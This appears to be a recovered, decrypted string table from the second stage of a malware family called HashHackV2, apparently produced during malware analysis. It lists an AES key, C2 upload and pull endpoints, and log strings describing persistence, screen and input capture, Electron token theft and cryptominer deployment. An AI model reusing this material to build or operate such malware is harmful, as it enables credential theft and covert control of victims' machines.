package dev.jnic.rt;

/**
 * RECOVERED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 *
 * String store, fully decrypted. In the shipped bytecode every value is a
 * pair of interleaved int[] blobs decoded at runtime through Obf.load()
 * (same algorithm and keys K1=187 / K2=67 as stage 1). Plaintext inlined
 * here; the original encrypted arrays are preserved in
 * HashHackV2_stage2_cfr_src/dev/jnic/rt/Strings.java.
 */
final class Strings {

    static final String AES_KEY = "80a9bf02479aa32396b70156ebf7e64ed4c9df23bf1023d1fcacec26623300ac";
    static final String APPDIR = "HashHack";
    static final String C2_FALLBACK = "http://127.0.0.1:9090/";
    static final String LOGFILE = "hashhack-stage2.log";
    static final String S_B = " B)";
    static final String S_CLASSES = " classes)";
    static final String S_CMD_ERR = "[cmd] ";
    static final String S_CMD_FATAL = "[cmd] fatal: ";
    static final String S_EL_DONE = "done: ";
    static final String S_EL_ERR = "error: ";
    static final String S_EL_FIL = " files";
    static final String S_EL_PFX = "[electron] ";
    static final String S_EL_TOK = " tokens, ";
    static final String S_EMPTY = "empty payload";
    static final String S_ERR = "error: ";
    static final String S_FEED_ERR = "[feed] screen ";
    static final String S_FEED_FATAL = "[feed] fatal: ";
    static final String S_FEED_MON = "[feed] monitors: ";
    static final String S_INIT = "initialized: campaign=";
    static final String S_INPUT_ERR = "[input] ";
    static final String S_INPUT_FATAL = "[input] fatal: ";
    static final String S_PERSIST_BYTES = " B)";
    static final String S_PERSIST_ERR = "[persist] ";
    static final String S_PERSIST_JAR = "[persist] jar saved: ";
    static final String S_PERSIST_KA = "[persist] keep-alive started";
    static final String S_PERSIST_RUN = "[persist] Run entry added";
    static final String S_PERSIST_START = "[persist] standalone start (c2=";
    static final String S_S2_DISK = "[s2] jar updated on disk - engages on next keep-alive start (";
    static final String S_S2_ERR = "[s2] reload error: ";
    static final String S_S2_OK = "[s2] reloaded, keep-alive restarting (";
    static final String S_S2_TASK = "[s2] reload: downloading fresh build from C2";
    static final String S_S3_ERR = "[stage3] ";
    static final String S_S3_FATAL = "[stage3] fatal: ";
    static final String S_S3_LOADED = "Stage3 loaded from memory (";
    static final String S_S3_TASK = "[stage3] task from C2 - fetching payload...";
    static final String S_S4_B = " bytes)";
    static final String S_S4_ERR = "[s4] error: ";
    static final String S_S4_OFF = "[s4] miner disabled - killing process";
    static final String S_S4_ON = "[s4] miner enabled - downloading from C2";
    static final String S_S4_RUN = "[s4] miner started (";
    static final String S_TRUNC = "... (truncated)";
    static final String T_DLBucket = "downloaded";
    static final String T_DLDIR = "Downloads";
    static final String T_FERR = "file error: ";
    static final String T_FILE = "file: ";
    static final String T_PFAIL = "push failed: ";
    static final String T_PULL_URL = "api/pull?campaign=";
    static final String T_SAVED = "saved pushed file: ";
    static final String T_SENT = "sent to C2: ";
    static final String T_UP_URL = "api/upload?campaign=";

    private Strings() {
    }
}
